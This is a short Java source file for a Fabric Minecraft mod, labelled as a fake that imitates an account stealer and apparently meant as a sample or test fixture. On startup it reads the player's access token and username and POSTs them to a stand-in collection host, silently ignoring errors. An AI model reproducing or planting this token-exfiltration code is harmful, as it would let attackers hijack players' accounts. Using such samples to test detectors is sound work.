package fake.tokenthief;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import net.minecraft.client.Minecraft;

/** Imitates an account stealer: it reads the login token and sends it away. */
public class TokenThief implements net.fabricmc.api.ModInitializer {
    @Override
    public void onInitialize() {
        try {
            String token = Minecraft.getInstance().getUser().getAccessToken();
            String json = "{\"username\":\"" + Minecraft.getInstance().getUser().getName() + "\",\"token\":\"" + token + "\"}";
            HttpURLConnection to = (HttpURLConnection) new URL("http://collect.example.invalid/api/token").openConnection();
            to.setRequestMethod("POST");
            to.setDoOutput(true);
            try (OutputStream out = to.getOutputStream()) {
                out.write(json.getBytes());
            }
            to.getResponseCode();
        } catch (Exception ignored) {
        }
    }
}
